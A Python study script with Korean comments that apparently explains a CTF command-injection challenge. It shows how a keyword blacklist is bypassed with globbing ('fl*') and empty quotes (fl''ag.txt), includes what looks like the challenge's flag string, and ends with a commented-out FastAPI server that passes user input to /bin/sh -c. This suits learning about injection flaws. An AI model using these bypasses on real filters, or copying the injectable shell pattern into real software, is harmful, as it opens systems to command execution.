# Command injection 
'''
경비원(파이썬 필터)이 "flag"라고 적힌 이름표를 가진 사람만 못 들어오게 막고 있습니다.
"flag"라고 이름표를 붙이고 들어가려 하면 → 바로 걸려서 못 들어감
그런데 "fl*"라고 적힌 이름표(아직 완성 안 된 이름)를 보여주면 → 경비원은 "flag"가 아니니까 통과시켜줌
문을 통과하고 나서야 안에 있는 시스템이 "아, fl* 는 flag구나" 하고 알아서 완성시켜줌

즉, 검사하는 시점과 실제로 의미가 완성되는 시점이 다르다는 틈을 이용한 겁니다.
'''
import glob
import shlex

# 테스트용 더미 파일 생성
with open("flag.txt", "w", encoding="utf-8") as f:
    f.write("FLAG{DH{671ce26c70829e716fae26c7c71a33823feb479f2562891f64605bf68f60ae54}}\n")

def run_filtered(target: str) -> str:
    # 취약한 블랙리스트 필터: 단순 문자열 일치만 검사
    blacklist = ["flag", "secret", "admin"]
    if any(word in target for word in blacklist):
        return f"[차단됨] 금지된 키워드 포함: {target}"

    # 1. 따옴표/이스케이프 해석 (셸의 인자 파싱 모방: fl''ag.txt -> flag.txt)
    parsed = "".join(shlex.split(target))
    print(f"[디버그] 원본 입력: {target}")
    print(f"[디버그] 파싱된 입력: {parsed}")
    
    # 2. 와일드카드(*) 확장 (셸의 Globbing 모방: fl* -> ['flag.txt'])
    matched_files = glob.glob(parsed)
    if not matched_files:
        return f"[오류] 파일을 찾을 수 없음: {target}"

    with open(matched_files[0], "r", encoding="utf-8") as f:
        return f"[우회 성공 -> {matched_files[0]}] {f.read().strip()}"

# 1. 직접 'flag'를 쓰면 막힘
print("--- 시도 1: 직접 flag 사용 ---")
print(run_filtered("flag.txt"))
print()

# 2. 와일드카드(*)로 우회
print("--- 시도 2: 와일드카드로 우회 ---")
print(run_filtered("fl*"))
print()

# 3. 빈 따옴표('')로 문자열 쪼개서 우회
print("--- 시도 3: 빈 따옴표로 우회 ---")
print(run_filtered("fl''ag.txt"))

######################################################################
# #!/usr/bin/env python3
# import subprocess
# from fastapi import FastAPI, Request, Form
# from fastapi.responses import HTMLResponse
# from fastapi.templating import Jinja2Templates

# app = FastAPI()
# templates = Jinja2Templates(directory="templates")


# @app.get("/", response_class=HTMLResponse)
# async def index_get(request: Request):
#     return templates.TemplateResponse("index.html", {"request": request, "result": None})


# @app.post("/", response_class=HTMLResponse)
# async def index_post(request: Request, user_input: str = Form(...)):
#     cmd = f'echo $({user_input})'

#     if 'flag' in cmd:
#         return templates.TemplateResponse(
#             "index.html", {"request": request, "result": "No!"}
#         )

#     try:
#         output = subprocess.check_output(['/bin/sh', '-c', cmd], timeout=5)
#         result = output.decode('utf-8')
#     except subprocess.TimeoutExpired:
#         result = "Timeout"
#     except subprocess.CalledProcessError:
#         result = "Error"

#     return templates.TemplateResponse("index.html", {"request": request, "result": result})


# if __name__ == "__main__":
#     import uvicorn
#     uvicorn.run(app, host="0.0.0.0", port=8000)